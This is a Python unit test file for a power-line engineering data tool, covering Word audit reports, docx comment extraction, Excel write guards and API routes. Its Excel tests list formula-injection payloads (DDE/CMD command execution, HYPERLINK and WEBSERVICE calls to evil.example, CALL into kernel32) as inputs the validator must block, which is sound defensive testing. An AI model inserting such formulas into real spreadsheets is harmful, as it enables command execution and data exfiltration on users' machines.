# -*- coding: utf-8 -*-
"""Word 审计报告（6 大要素 / <1.0s / 无损重读 / 零 docxtpl）、Word 批注提取、
Excel 高危公式/母版覆写/路径穿越拦截、对话改表公式列护栏与 6 个扩展 API + 403 管理员守卫单元测试。
同时兼容 power_ai (Python 3.13 + unittest) 与 Python 3.11 (pytest)。
"""
from __future__ import annotations

import io
import json
import sys
import tempfile
import threading
import time
import types
import unittest
import urllib.error
import urllib.request
import zipfile
from http.cookiejar import CookieJar
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import MagicMock, patch

import openpyxl
from docx import Document
from openpyxl.worksheet.datavalidation import DataValidation

_REPO_ROOT = Path(__file__).resolve().parents[2]
if str(_REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(_REPO_ROOT))


def _ensure_py311_compat() -> bool:
    """在 Python 3.13 (power_ai) 下零操作直通；仅在精简 Python 3.11 环境提供非侵入导入兼容。"""
    if sys.version_info >= (3, 12):
        return False
    # 1) PyMuPDF 1.23 提供 fitz，补齐 pymupdf 别名
    if "pymupdf" not in sys.modules:
        try:
            import pymupdf  # noqa: F401
        except ImportError:
            try:
                import fitz as _fitz
                sys.modules["pymupdf"] = _fitz
            except ImportError:
                pass
    # 2) 若缺失 langgraph.checkpoint.sqlite，仅补最小占位避免阻断非 graph 模块导入
    try:
        import langgraph.checkpoint.sqlite  # noqa: F401
    except ImportError:
        import importlib
        try:
            importlib.import_module("langgraph.checkpoint")
        except Exception:  # noqa: BLE001
            _lg = sys.modules.setdefault("langgraph", types.ModuleType("langgraph"))
            _cp = sys.modules.setdefault("langgraph.checkpoint", types.ModuleType("langgraph.checkpoint"))
            _lg.checkpoint = _cp
        _sq = types.ModuleType("langgraph.checkpoint.sqlite")
        _sq.SqliteSaver = type("SqliteSaver", (), {})
        sys.modules["langgraph.checkpoint.sqlite"] = _sq
    # 3) Python 3.11 解析 tizi/extractors/outage_transfer.py 的 Py3.12+ f-string 反斜杠会报 SyntaxError，
    #    仅在 tizi 未加载且导入触发 SyntaxError 时将 tizi 注册为命名空间包以加载子模块。
    if "tizi" not in sys.modules:
        try:
            import tizi  # noqa: F401
        except SyntaxError:
            pkg = types.ModuleType("tizi")
            pkg.__path__ = [str(_REPO_ROOT / "tizi")]
            pkg.__package__ = "tizi"
            sys.modules["tizi"] = pkg
            return True
    elif not hasattr(sys.modules["tizi"], "TiziJob"):
        return True
    return False


_PY311_SHIMMED = _ensure_py311_compat()

import document_tools
from excel_skills import (
    ExcelSkills,
    describe_workbook_safe,
    inspect_workbook_metadata,
    safe_update_workbook_cells,
    validate_formula_safe,
    write_analysis_workbook,
)
from skill_runtime import SkillStore
from tizi.api.routes import dispatch_harness_get, dispatch_harness_post
from tizi.harness.workspace import TiziWorkspace
from tizi.provenance import append_revision, make_evidence, make_prov
from tizi.report_docx import (
    DEFAULT_AUDIT_TEMPLATE_PATH,
    TiziAuditDocxRenderer,
    build_audit_report_payload,
)
from tizi.schemas.base import SideEffectLevel
from tizi.store import SHEET_ORDER, ProjectTiziStore
from tizi.tools import list_registered_tools
from tizi.tools.chat_table_edit import (
    check_chat_edit_column_guard,
    get_sheet_protected_columns,
    plan_and_build_proposal,
)
from tizi.tools.report_export import tizi_audit_docx_export


def _build_rich_sample_store() -> tuple[ProjectTiziStore, list[dict]]:
    store = ProjectTiziStore()
    store.set_sheet("基本信息", [
        {
            "out": {
                "单项工程名称": "220kV龙泉山输电线路工程",
                "电压等级": "220kV",
                "设计阶段": "施工图设计",
                "线路段名称": "主干段一",
                "线路亘长（km）": 49.237,
                "汽车运距（km）": 15.0,
            },
            "prov": {
                "单项工程名称": make_prov("extract", source="01_设计说明书.pdf", page=2, conf=0.99),
                "电压等级": make_prov("extract", source="01_设计说明书.pdf", page=2, conf=0.99),
                "线路亘长（km）": make_prov("extract", source="01_设计说明书.pdf", page=5, conf=0.98),
            },
        }
    ])

    rev_prov = append_revision(
        make_prov("extract", source="02_结构杆塔明细表.pdf", page=3, conf=0.96, machine_value=23.50),
        action="manual",
        old_val=23.50,
        new_val=23.74,
        note="按变更单补加爬梯重量0.24t",
    )
    rev_prov["method"] = "manual"
    rev_prov["status"] = "confirmed"

    conflict_prov = make_prov(
        "vlm_visual_read",
        source="03_基础施工图.pdf",
        page=12,
        conf=0.72,
        status="conflict",
        note="OCR=13.9 vs VLM=13.0，小字号分歧待裁决",
        conflict_candidates=[13.9, 13.0],
        evidences=[make_evidence("基础详图", "03_基础施工图.pdf", page=12, bbox=[10, 20, 80, 40])],
    )
    conflict_prov["engine"] = "ocr_vlm_reconciled"

    pending_prov = make_prov(
        "ocr_local",
        source="04_电气杆塔明细表.pdf",
        page=7,
        conf=0.81,
        status="pending",
        note="扫描页待复核",
        evidences=[make_evidence("电气塔位表", "04_电气杆塔明细表.pdf", page=7)],
    )
    pending_prov["engine"] = "rapid_onnx"

    cad_prov = make_prov("extract", source="05_基础详图.dxf", page=1, conf=1.0)
    cad_prov["engine"] = "cad_dxf"

    store.set_sheet("杆塔明细表", [
        {
            "out": {"线路段名称": "主干段一", "杆塔号": "NA116", "杆塔型号": "2E1Y7-GFJ3", "杆塔.全重(t)": 23.74},
            "prov": {
                "杆塔号": make_prov("extract", source="02_结构杆塔明细表.pdf", page=3, conf=0.99),
                "杆塔.全重(t)": rev_prov,
            },
        },
        {
            "out": {"线路段名称": "主干段一", "杆塔号": "NA117", "杆塔型号": "2E1Y7-ZM2", "杆塔.全重(t)": 13.9},
            "prov": {
                "杆塔号": pending_prov,
                "杆塔.全重(t)": conflict_prov,
            },
        },
    ])
    store.set_sheet("基础库", [
        {
            "out": {"基础型号": "WK1490(8.5)", "基础类型": "挖孔桩基础", "基础.砼量(m³)": 12.4},
            "prov": {"基础.砼量(m³)": cad_prov},
        }
    ])

    checks = [
        {"code": "CHK-01", "name": "杆塔总基数一致性校验", "actual": 2, "expect": 2, "diff": 0, "rate": 0.0, "unit": "基", "ok": True, "note": "全线总基数完全一致"},
        {"code": "CHK-05", "name": "角钢塔总重与材料清册对账", "actual": 37.64, "expect": 38.50, "diff": -0.86, "rate": -0.022, "unit": "t", "ok": False, "kind": "normal", "root_cause": "清册含螺栓包装余量"},
        {"code": "CHK-07", "name": "基础腿数与型号完整性", "actual": 1, "expect": 2, "coverage": 0.5, "ok": False, "kind": "incomplete", "severity": "error", "note": "尚有 1 基基础型号缺图"},
        {"code": "CHK-12", "name": "基础库手工模板说明", "actual": 1, "expect": None, "ok": False, "kind": "skipped_manual_lib", "note": "按规范免提"},
    ]
    return store, checks


def _make_docx_with_comments(path: Path) -> Path:
    doc = Document()
    doc.add_heading("一、总说明", level=1)
    doc.add_heading("1.1 线路概况", level=2)
    doc.add_paragraph("本工程为220kV双回路架空输电线路。")
    tbl = doc.add_table(rows=2, cols=2)
    tbl.rows[0].cells[0].text = "参数"
    tbl.rows[0].cells[1].text = "数值"
    tbl.rows[1].cells[0].text = "线路长度"
    tbl.rows[1].cells[1].text = "49.2km"
    doc.save(str(path))

    comments_xml = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        '  <w:comment w:id="0" w:author="张工" w:initials="ZG" w:date="2026-12-11T10:30:00Z">'
        '    <w:p><w:r><w:t>请核实双回路长度是否含变电站进出线。</w:t></w:r></w:p>'
        '  </w:comment>'
        '  <w:comment w:id="1" w:author="李审" w:initials="LS" w:date="2026-12-11T11:00:00Z">'
        '    <w:p><w:r><w:t>已对照平断面图复核无误。</w:t></w:r></w:p>'
        '  </w:comment>'
        '</w:comments>'
    ).encode("utf-8")

    buf = io.BytesIO()
    with zipfile.ZipFile(path, "r") as zin, zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == "word/document.xml":
                text = data.decode("utf-8")
                marker = "<w:r><w:t>本工程为220kV双回路架空输电线路。</w:t></w:r>"
                anchor_xml = (
                    '<w:commentRangeStart w:id="0"/>'
                    + marker
                    + '<w:commentRangeEnd w:id="0"/><w:r><w:commentReference w:id="0"/></w:r>'
                )
                text = text.replace(marker, anchor_xml, 1)
                data = text.encode("utf-8")
            zout.writestr(item, data)
        zout.writestr("word/comments.xml", comments_xml)
    path.write_bytes(buf.getvalue())
    return path


class TestReportDocxAndExcelGuard(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp_path = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()

    # ------------------------------------------------------------------
    # 1. Word 审计报告：模板、6 大要素、<1.0s 渲染、无损重读、零 docxtpl、工具注册
    # ------------------------------------------------------------------
    def test_word_audit_report_six_elements_under_1s_and_no_docxtpl(self):
        self.assertTrue(DEFAULT_AUDIT_TEMPLATE_PATH.is_file(), "院标 Word 母版文件必须存在")
        store, checks = _build_rich_sample_store()
        metrics = {
            "files": ["01_设计说明书.pdf", "02_结构杆塔明细表.pdf", "05_基础详图.dxf", "06_原始图纸.dwg", "07_材料清册.xlsx"],
        }
        skills_snap = [
            {"id": "power-line-tizi-audit", "name": "输电线路全9表提资审计", "version": "1.0.0", "applicable_sheets": ["杆塔明细表", "基础库"]},
            {"id": "yunnan-land-acquisition-2021", "name": "云南2021征地清理费核算", "version": "2021.1", "applicable_sheets": ["勘测信息一览表"]},
        ]
        payload = build_audit_report_payload(
            store,
            checks,
            metrics=metrics,
            signoff_note="造价员已复核偏差并同意归档",
            skills_catalog=skills_snap,
        )

        out_docx = self.tmp_path / "audit_report.docx"
        renderer = TiziAuditDocxRenderer()
        t0 = time.perf_counter()
        result_path = renderer.render(payload, out_docx)
        elapsed = time.perf_counter() - t0

        self.assertTrue(Path(result_path).is_file())
        self.assertLess(elapsed, 1.0, f"离线渲染耗时超标：{elapsed:.3f}s >= 1.0s")
        self.assertNotIn("docxtpl", sys.modules, "严禁加载 LGPL-2.1 依赖 docxtpl")

        # python-docx 无损重读校验
        doc = Document(str(out_docx))
        all_text_parts = [p.text for p in doc.paragraphs]
        for sec in doc.sections:
            all_text_parts.extend(p.text for p in sec.header.paragraphs)
            all_text_parts.extend(p.text for p in sec.footer.paragraphs)
        for tbl in doc.tables:
            for row in tbl.rows:
                for cell in row.cells:
                    all_text_parts.append(cell.text)
        full_text = "\n".join(all_text_parts)

        self.assertNotIn("{{", full_text, "报告存在未替换的占位符")
        self.assertNotIn("}}", full_text, "报告存在未替换的占位符")

        # 要素 ①：工程概况与输入资料/载体统计（含 CAD 源与 OCR 引擎分布）
        self.assertIn("220kV龙泉山输电线路工程", full_text)
        self.assertIn("DXF", full_text)
        self.assertIn("DWG", full_text)
        self.assertTrue("RapidONNX" in full_text or "CAD 矢量直提" in full_text)

        # 要素 ②：全 9 张提资表提取汇总
        for sname in SHEET_ORDER:
            self.assertIn(sname, full_text, f"9表汇总缺失工作表：{sname}")

        # 要素 ③：CHK-01~17 校验明细及底纹
        for code in ("CHK-01", "CHK-05", "CHK-07", "CHK-12"):
            self.assertIn(code, full_text)
        chk_tbl_xml = doc.tables[4]._tbl.xml
        self.assertIn("E8F5E9", chk_tbl_xml)  # PASS 绿底
        self.assertIn("FFF8E1", chk_tbl_xml)  # WARN 黄底
        self.assertIn("FFEBEE", chk_tbl_xml)  # BLOCK 红底

        # 要素 ④：人工修订台账
        self.assertIn("23.5", full_text)
        self.assertIn("23.74", full_text)
        self.assertIn("按变更单补加爬梯重量0.24t", full_text)

        # 要素 ⑤：未确认/冲突项逐条复核清单
        self.assertIn("NA117", full_text)
        self.assertIn("03_基础施工图.pdf P12", full_text)
        self.assertIn("04_电气杆塔明细表.pdf P7", full_text)

        # 要素 ⑥：启用规则与 SKILL.md 版本快照
        self.assertIn("rules.aux_20261208.yaml", full_text)
        self.assertIn("power-line-tizi-audit", full_text)
        self.assertIn("yunnan-land-acquisition-2021", full_text)

    def test_word_audit_report_chk_blocking_warn_signed_rate_and_200_row_truncation(self):
        store = ProjectTiziStore()
        # 构造 205 条修订与 205 条待复核项，验证 >200 截断提示
        many_rows = []
        for i in range(205):
            pv = append_revision(
                make_prov("ocr_local", source="scan.pdf", page=1, status="pending", machine_value=i),
                action="manual",
                old_val=i,
                new_val=i + 1,
                note=f"修订{i}",
            )
            pv["status"] = "pending"
            many_rows.append({"out": {"杆塔号": f"N{i + 1}", "杆塔.全重(t)": i + 1}, "prov": {"杆塔.全重(t)": pv}})
        store.set_sheet("杆塔明细表", many_rows)

        # 覆盖 CHK-12/14/15/16/17 阻断与非阻断告警、无符号 rate 配合负 diff
        checks = [
            {"code": "CHK-12", "name": "地形比例横向闭合", "actual": 115, "expect": 100, "diff": 15, "rate": 0.15, "unit": "%", "ok": False, "kind": "blocking", "required_for_export": True},
            {"code": "CHK-14", "name": "导线长度硬线复核", "actual": 20.0, "expect": 40.0, "diff": -20.0, "rate": 0.50, "unit": "km", "ok": False, "kind": "warn", "required_for_export": False},
            {"code": "CHK-15", "name": "OPGW 光缆表漏提阻断", "actual": 0.0, "expect": 12.0, "diff": -12.0, "rate": 1.0, "unit": "km", "ok": False, "kind": "blocking", "required_for_export": True},
            {"code": "CHK-16", "name": "单基永久占地越界", "actual": 6.2, "expect": 5.0, "diff": 1.2, "rate": 0.24, "unit": "亩", "ok": False, "required_for_export": True},
            {"code": "CHK-17", "name": "枚举互斥违规", "actual": 3, "expect": 0, "diff": 3, "ok": False, "kind": "blocking"},
            {"code": "CHK-08", "name": "基础库按规范免提", "actual": 0, "expect": None, "ok": False, "kind": "skipped_manual_lib"},
        ]
        payload = build_audit_report_payload(store, checks)
        by_code = {c["code"]: c for c in payload.chk_results}

        # 阻断项必须全部落 BLOCK，严禁降级为 WARN
        for blk_code in ("CHK-12", "CHK-15", "CHK-16", "CHK-17"):
            self.assertEqual(by_code[blk_code]["status"], "BLOCK", f"{blk_code} 必须归类为 BLOCK")
        # ok=False, kind=warn, required_for_export=False 必须归类为 WARN，严禁误判为 INFO
        self.assertEqual(by_code["CHK-14"]["status"], "WARN")
        self.assertEqual(by_code["CHK-08"]["status"], "INFO")
        # 负偏差（actual < expect, diff < 0）搭配无符号 rate=0.50 必须显示 -50.0%
        self.assertEqual(by_code["CHK-14"]["delta"], "-50.0%")
        self.assertEqual(by_code["CHK-15"]["delta"], "-100.0%")
        self.assertEqual(by_code["CHK-12"]["delta"], "+15.0%")

        out_docx = self.tmp_path / "truncation_audit.docx"
        TiziAuditDocxRenderer().render(payload, out_docx)
        doc = Document(str(out_docx))
        rev_last = " ".join(c.text for c in doc.tables[5].rows[-1].cells)
        unc_last = " ".join(c.text for c in doc.tables[6].rows[-1].cells)
        self.assertIn("其余 5 条已省略，完整明细请见 tizi_audit.xlsx", rev_last)
        self.assertIn("其余 5 条已省略，完整明细请见 tizi_audit.xlsx", unc_last)

    def test_tizi_audit_docx_export_tool_registered_and_executes(self):
        tools = list_registered_tools()
        by_name = {t["name"]: t for t in tools}
        self.assertGreaterEqual(len(tools), 23, f"原有 22 工具 + 新增 1 工具应 >= 23，实际 {len(tools)}")
        self.assertIn("tizi_audit_docx_export", by_name)
        self.assertEqual(by_name["tizi_audit_docx_export"]["side_effect"], SideEffectLevel.EXPORT.value)
        self.assertIn("workbook_store_patch", by_name)
        self.assertIn("tizi_excel_export", by_name)

        store, checks = _build_rich_sample_store()
        ws = TiziWorkspace(self.tmp_path / "job_ws", session_id="s-docx-1")
        res = tizi_audit_docx_export(workspace=ws, store=store, checks=checks, signoff_note="自动导出验证")
        self.assertTrue(res.ok)
        self.assertTrue(res.artifact_uri and res.artifact_uri.endswith("tizi_audit_report.docx"))
        self.assertTrue(Path(res.data["file_path"]).is_file())
        self.assertEqual(res.data["summary"]["chk_pass"], 1)
        self.assertEqual(res.data["summary"]["chk_warn"], 1)
        self.assertEqual(res.data["summary"]["chk_block"], 1)
        self.assertEqual(res.data["summary"]["unconfirmed_count"], 2)

    # ------------------------------------------------------------------
    # 2. Word 只读结构与批注提取（document_tools.py）
    # ------------------------------------------------------------------
    def test_extract_docx_structure_and_comments(self):
        doc_path = _make_docx_with_comments(self.tmp_path / "review_spec.docx")
        res = document_tools.extract_docx_structure_and_comments(doc_path)

        self.assertEqual(res["stats"]["heading_count"], 2)
        self.assertEqual(res["headings"][0]["level"], 1)
        self.assertEqual(res["headings"][0]["text"], "一、总说明")
        self.assertEqual(res["headings"][1]["level"], 2)
        self.assertEqual(res["headings"][1]["text"], "1.1 线路概况")
        self.assertEqual(res["stats"]["table_count"], 1)
        self.assertEqual(res["tables"][0]["rows"][1], ["线路长度", "49.2km"])
        self.assertEqual(res["stats"]["comment_count"], 2)
        c0, c1 = res["comments"]
        self.assertEqual(c0["id"], "0")
        self.assertEqual(c0["author"], "张工")
        self.assertIn("变电站进出线", c0["text"])
        self.assertIn("220kV双回路", c0["paragraph_text"])
        self.assertEqual(c1["id"], "1")
        self.assertEqual(c1["author"], "李审")

        plain_path = self.tmp_path / "plain.docx"
        d2 = Document()
        d2.add_paragraph("无批注正文")
        d2.save(str(plain_path))
        res2 = document_tools.extract_docx_structure_and_comments(plain_path)
        self.assertEqual(res2["comments"], [])
        self.assertEqual(res2["stats"]["comment_count"], 0)

    # ------------------------------------------------------------------
    # 3. Excel 安全护栏：高危公式黑名单、公式掩码/母版覆写拦截、路径穿越、元数据探查
    # ------------------------------------------------------------------
    def test_excel_formula_blacklist_blocks_all_dangerous_payloads(self):
        bad_formulas = [
            "=CMD|' /C calc'!A0",
            "+CMD|'/C calc'!A0",
            '=HYPERLINK("http://evil.example/steal","点击")',
            '=WEBSERVICE("http://127.0.0.1:8080/leak")',
            '=INDIRECT("A1")',
            '=CALL("Kernel32","WinExec","JC","calc",5)',
            '=REGISTER.ID("user32","MessageBoxA")',
            "='C:\\secret\\[budget.xlsx]Sheet1'!A1",
            "=[other_book.xlsx]Sheet1!B2",
            '=DDE("cmd","/c whoami","a")',
            '=FILTERXML("<a/>","//a")',
        ]
        for bad_formula in bad_formulas:
            with self.subTest(formula=bad_formula):
                ok, reason = validate_formula_safe(bad_formula)
                self.assertFalse(ok, f"高危公式未被拦截：{bad_formula}")
                self.assertTrue(bool(reason))

        for safe_formula in ("=SUM(A2:A10)", "=ROUND(B2*1.13,2)", "=IF(C2>0,C2,0)", "普通文本", 123.45):
            with self.subTest(safe_formula=safe_formula):
                ok, reason = validate_formula_safe(safe_formula)
                self.assertTrue(ok, f"安全公式被误拦：{safe_formula} -> {reason}")

    def test_excel_metadata_formula_mask_template_and_sandbox_guards(self):
        sandbox = self.tmp_path / "sandbox"
        sandbox.mkdir()
        outside = self.tmp_path / "outside"
        outside.mkdir()

        wb_path = sandbox / "calc_sheet.xlsx"
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "工程量"
        ws["A1"] = "项目"
        ws["B1"] = "数量"
        ws["A2"] = "砼量"
        ws["B2"] = "=SUM(C2:D2)"
        ws.merge_cells("E1:F1")
        ws["E1"] = "合并表头"
        dv = DataValidation(type="list", formula1='"甲供,乙供"', allow_blank=True)
        ws.add_data_validation(dv)
        dv.add("G2:G10")
        wb.save(wb_path)
        wb.close()

        meta = describe_workbook_safe(wb_path, allowed_dirs=[sandbox])
        meta2 = inspect_workbook_metadata(wb_path)
        self.assertEqual(meta["sheet_count"], 1)
        self.assertEqual(meta["total_merged_ranges"], 1)
        self.assertEqual(meta["total_formulas"], 1)
        self.assertEqual(meta["total_data_validations"], 1)
        self.assertEqual(meta2["total_formulas"], 1)
        sh = meta["sheets"][0]
        self.assertEqual(sh["formula_cells"], ["B2"])
        self.assertEqual(sh["merged_ranges"], ["E1:F1"])

        # 路径穿越拦截
        with self.assertRaisesRegex(ValueError, "路径越权"):
            describe_workbook_safe(sandbox / ".." / "outside" / "leak.xlsx", allowed_dirs=[sandbox])
        with self.assertRaisesRegex(ValueError, "路径越权"):
            write_analysis_workbook(
                sandbox / ".." / "outside" / "escape.xlsx",
                {"S": [["a", "b"]]},
                allowed_dirs=[sandbox],
            )

        # 受保护院标母版覆写拦截
        with self.assertRaisesRegex(ValueError, "母版只读保护"):
            write_analysis_workbook(
                sandbox / "line_tizi_template.xlsx",
                {"基本信息": [["x"]]},
                allowed_dirs=[sandbox],
            )

        # 拒绝覆写含公式格工作簿 & safe_update_workbook_cells 拒绝覆盖公式格
        with self.assertRaisesRegex(ValueError, "公式"):
            write_analysis_workbook(wb_path, {"工程量": [["覆盖"]]}, allowed_dirs=[sandbox])
        with self.assertRaisesRegex(ValueError, "公式只读掩码"):
            safe_update_workbook_cells(wb_path, "工程量", {"B2": 999}, allowed_dirs=[sandbox])
        with self.assertRaisesRegex(ValueError, "公式安全拦截"):
            safe_update_workbook_cells(
                wb_path,
                "工程量",
                {"A2": '=HYPERLINK("http://evil.example","x")'},
                allowed_dirs=[sandbox],
                allow_formulas=True,
            )

        upd = safe_update_workbook_cells(wb_path, "工程量", {"A2": "基础砼量"}, allowed_dirs=[sandbox])
        self.assertTrue(upd["ok"])

        # write_analysis_workbook 高危公式拒写 + 正常创建分析表
        with self.assertRaisesRegex(ValueError, "公式安全拦截"):
            write_analysis_workbook(
                sandbox / "bad.xlsx",
                {"分析": [["=CMD|'/C calc'!A0"]]},
                allowed_dirs=[sandbox],
            )
        ok_res = write_analysis_workbook(
            sandbox / "diff_analysis.xlsx",
            {"差异分析": [["物资", "差值"], ["角钢塔", "=SUM(B2:B2)"]]},
            allowed_dirs=[sandbox],
            allow_formulas=True,
        )
        self.assertTrue(ok_res["ok"])
        self.assertTrue((sandbox / "diff_analysis.xlsx").is_file())

        # ExcelSkills.edit 保护公式单元格 & 拦截高危 formula
        skills = SkillStore(self.tmp_path / "sk", _REPO_ROOT / "skill_templates")
        ex = ExcelSkills(self.tmp_path / "exdata", skills)
        item = ex.snapshot(wb_path, "calc_sheet.xlsx")
        with self.assertRaisesRegex(ValueError, "公式只读掩码"):
            ex.edit(item, "工程量", "B2", "123", "number")
        with self.assertRaisesRegex(ValueError, "公式安全拦截"):
            ex.edit(item, "工程量", "A2", '=WEBSERVICE("http://evil.example")', "formula")

    # ------------------------------------------------------------------
    # 4. 对话改表（chat_table_edit.py）公式区与受保护列禁区校验
    # ------------------------------------------------------------------
    def test_chat_table_edit_protected_formula_and_default_column_guards(self):
        prot = get_sheet_protected_columns("基础明细表")
        self.assertIn("有筋护壁钢筋.A腿", prot["formula_cols"])
        self.assertIn("单项工程名称", prot["virtual_cols"])
        self.assertGreater(len(prot["forbidden_default_cols"]), 0)

        ok1, msg1 = check_chat_edit_column_guard("基础明细表", "有筋护壁钢筋.A腿", 50.0)
        self.assertFalse(ok1)
        self.assertIn("公式保护区", msg1)

        ok2, msg2 = check_chat_edit_column_guard("基础明细表", "单项工程名称", "任意工程")
        self.assertFalse(ok2)
        self.assertIn("虚拟", msg2)

        ok3, msg3 = check_chat_edit_column_guard("杆塔明细表", "杆塔.全重(t)", "=CMD|'/C calc'!A0")
        self.assertFalse(ok3)
        self.assertIn("公式安全拦截", msg3)

        ok4, msg4 = check_chat_edit_column_guard("杆塔明细表", "杆塔.全重(t)", "=SUM(A1:A5)")
        self.assertFalse(ok4)
        self.assertIn("Excel 公式", msg4)

        ok5, _ = check_chat_edit_column_guard("杆塔明细表", "杆塔.全重(t)", 18.5)
        self.assertTrue(ok5)

        store = ProjectTiziStore()
        store.set_sheet("基础明细表", [
            {"out": {"杆塔号": "N1", "有筋护壁钢筋.A腿": None}, "prov": {}},
        ])
        mock_gw = MagicMock()
        mock_gw.text_configured = True
        mock_gw.call_text_json.return_value = (
            {
                "op": "set_value",
                "rule_summary": "尝试覆写母版公式列",
                "overwrite_manual": False,
                "target": {"sheet": "基础明细表", "scope": "column", "columns": ["有筋护壁钢筋.A腿"], "row_indices": [0], "row_filter": {}},
                "set_spec": {"action": "edit", "value": 88.0},
            },
            {"total_tokens": 10},
        )
        res = plan_and_build_proposal(
            store=store,
            user_text="把有筋护壁钢筋A腿改成88",
            ui_context={"active_sheet": "基础明细表"},
            gateway=mock_gw,
        )
        self.assertTrue(res["ok"])
        prop = res["proposal"]
        self.assertEqual(prop["stats"]["rejected_guardrail"], 1)
        self.assertEqual(prop["stats"]["selected_count"], 0)
        self.assertFalse(prop["items"][0]["guardrail_ok"])
        self.assertFalse(prop["items"][0]["selected"])

    # ------------------------------------------------------------------
    # 5. 6 个扩展 HTTP API 路由分发 + server.py:293 非管理员调 /api/tizi/mcp/toggle 返 403
    # ------------------------------------------------------------------
    def test_six_extended_api_routes_and_sid_compatibility(self):
        store, checks = _build_rich_sample_store()
        ws = TiziWorkspace(self.tmp_path / "api_ws", session_id="sid-test-01")
        out_dir = self.tmp_path / "api_out"
        out_dir.mkdir()
        fake_job = SimpleNamespace(
            workspace=ws,
            out_dir=out_dir,
            folder="",
            project_name="220kV龙泉山输电线路工程",
            signoff_note="",
            pipe=SimpleNamespace(store=store, workbook_checks=checks, checks=checks, discovered=[]),
        )

        # 1) GET /api/tizi/engines/status（兼容 session_id）
        h1, r1 = dispatch_harness_get(fake_job, "/api/tizi/engines/status", {"session_id": ["s-001"]})
        self.assertTrue(h1 and r1["ok"])
        self.assertEqual(r1["sid"], "s-001")
        self.assertIsInstance(r1.get("engines"), list)

        # 2) GET /api/tizi/mcp/servers（真实对接 tizi.mcp.get_mcp_bridge，兼容 sid）
        h2, r2 = dispatch_harness_get(fake_job, "/api/tizi/mcp/servers", {"sid": ["s-002"]})
        self.assertTrue(h2 and r2["ok"])
        self.assertEqual(r2["sid"], "s-002")
        self.assertIn("servers", r2)
        self.assertIsInstance(r2["servers"], list)

        # 3) POST /api/tizi/mcp/health（兼容 session_id）
        h3, r3 = dispatch_harness_post(fake_job, "/api/tizi/mcp/health", {"session_id": "s-003"})
        self.assertTrue(h3 and r3["ok"])
        self.assertEqual(r3["sid"], "s-003")

        # 4) POST /api/tizi/mcp/toggle（使用 mock bridge 验证调用与返回）
        mock_bridge = MagicMock()
        mock_bridge.toggle_server.return_value = {"ok": True, "server_id": "rapid_onnx_ocr", "enabled": False, "message": "已停用"}
        with patch("tizi.api.routes._get_mcp_bridge_safe", return_value=mock_bridge):
            h4, r4 = dispatch_harness_post(
                fake_job,
                "/api/tizi/mcp/toggle",
                {"sid": "s-004", "server_id": "rapid_onnx_ocr", "enabled": False, "approve_manifest": True},
            )
        self.assertTrue(h4 and r4["ok"])
        self.assertEqual(r4["sid"], "s-004")
        mock_bridge.toggle_server.assert_called_once_with("rapid_onnx_ocr", False, approve_manifest=True)

        # 5) POST /api/tizi/report/docx（生成真实 Word 审计报告并同步至 out_dir）
        h5, r5 = dispatch_harness_post(
            fake_job,
            "/api/tizi/report/docx",
            {"session_id": "s-005", "signoff_note": "API导出验证"},
        )
        self.assertTrue(h5 and r5["ok"])
        self.assertEqual(r5["sid"], "s-005")
        self.assertTrue(Path(r5["file_path"]).is_file())
        self.assertTrue((out_dir / r5["file_name"]).is_file())
        self.assertEqual(r5["summary"]["chk_pass"], 1)

        # 6) GET /api/tizi/skills/catalog（验证保留 SkillSummary.to_dict() 完整字段）
        h6, r6 = dispatch_harness_get(fake_job, "/api/tizi/skills/catalog", {"sid": ["s-006"]})
        self.assertTrue(h6 and r6["ok"])
        self.assertEqual(r6["sid"], "s-006")
        self.assertIsInstance(r6.get("skills"), list)
        if r6["skills"]:
            first_sk = r6["skills"][0]
            self.assertIn("summary_tokens", first_sk)
            self.assertIn("required_mcp_tools", first_sk)
            self.assertIn("references", first_sk)

        # 7) 验证 integrations 特性开关关闭时透出 disabled_by_flag: True，开启时不透出
        with patch(
            "tizi.api.routes._load_integrations_flags",
            return_value={
                "enable_mcp_bridge": False,
                "enable_skill_md": False,
                "enable_cad_dxf": False,
                "mcp": {"enabled": False},
                "skills": {"enabled": False},
                "cad": {"enabled": False, "allow_dwg_via_local_oda": False},
            },
        ):
            _, rm_off = dispatch_harness_get(fake_job, "/api/tizi/mcp/servers", {})
            _, rs_off = dispatch_harness_get(fake_job, "/api/tizi/skills/catalog", {})
            _, rc_off = dispatch_harness_post(fake_job, "/api/tizi/cad/detect-oda", {})
            self.assertTrue(rm_off.get("disabled_by_flag"))
            self.assertTrue(rs_off.get("disabled_by_flag"))
            self.assertTrue(rc_off.get("disabled_by_flag"))
            self.assertIn("servers", rm_off)
            self.assertIn("skills", rs_off)
            self.assertIn("available", rc_off)

        with patch(
            "tizi.api.routes._load_integrations_flags",
            return_value={
                "enable_mcp_bridge": True,
                "enable_skill_md": True,
                "enable_cad_dxf": True,
                "mcp": {"enabled": True},
                "skills": {"enabled": True},
                "cad": {"enabled": True, "allow_dwg_via_local_oda": True},
            },
        ):
            _, rm_on = dispatch_harness_get(fake_job, "/api/tizi/mcp/servers", {})
            _, rs_on = dispatch_harness_get(fake_job, "/api/tizi/skills/catalog", {})
            _, rc_on = dispatch_harness_post(fake_job, "/api/tizi/cad/detect-oda", {})
            self.assertFalse(rm_on.get("disabled_by_flag", False))
            self.assertFalse(rs_on.get("disabled_by_flag", False))
            self.assertFalse(rc_on.get("disabled_by_flag", False))

    def test_server_admin_routes_blocks_non_admin_mcp_toggle_with_403(self):
        # 静态检查 server.py:293 ADMIN_ROUTES（在任何 Python 版本下均严格校验）
        srv_text = (_REPO_ROOT / "server.py").read_text(encoding="utf-8")
        self.assertIn("'/api/tizi/mcp/toggle'", srv_text)

        # 动态 HTTP 端到端校验（当可导入完整 server 时执行真实普通用户 403 / 管理员 200 拦截测试）
        if _PY311_SHIMMED or not hasattr(sys.modules.get("tizi"), "TiziJob"):
            # 精简 Python 3.11 环境仍通过 AST 验证 ADMIN_ROUTES 元组含 '/api/tizi/mcp/toggle'
            import ast
            tree = ast.parse(srv_text)
            admin_tuple = None
            for node in tree.body:
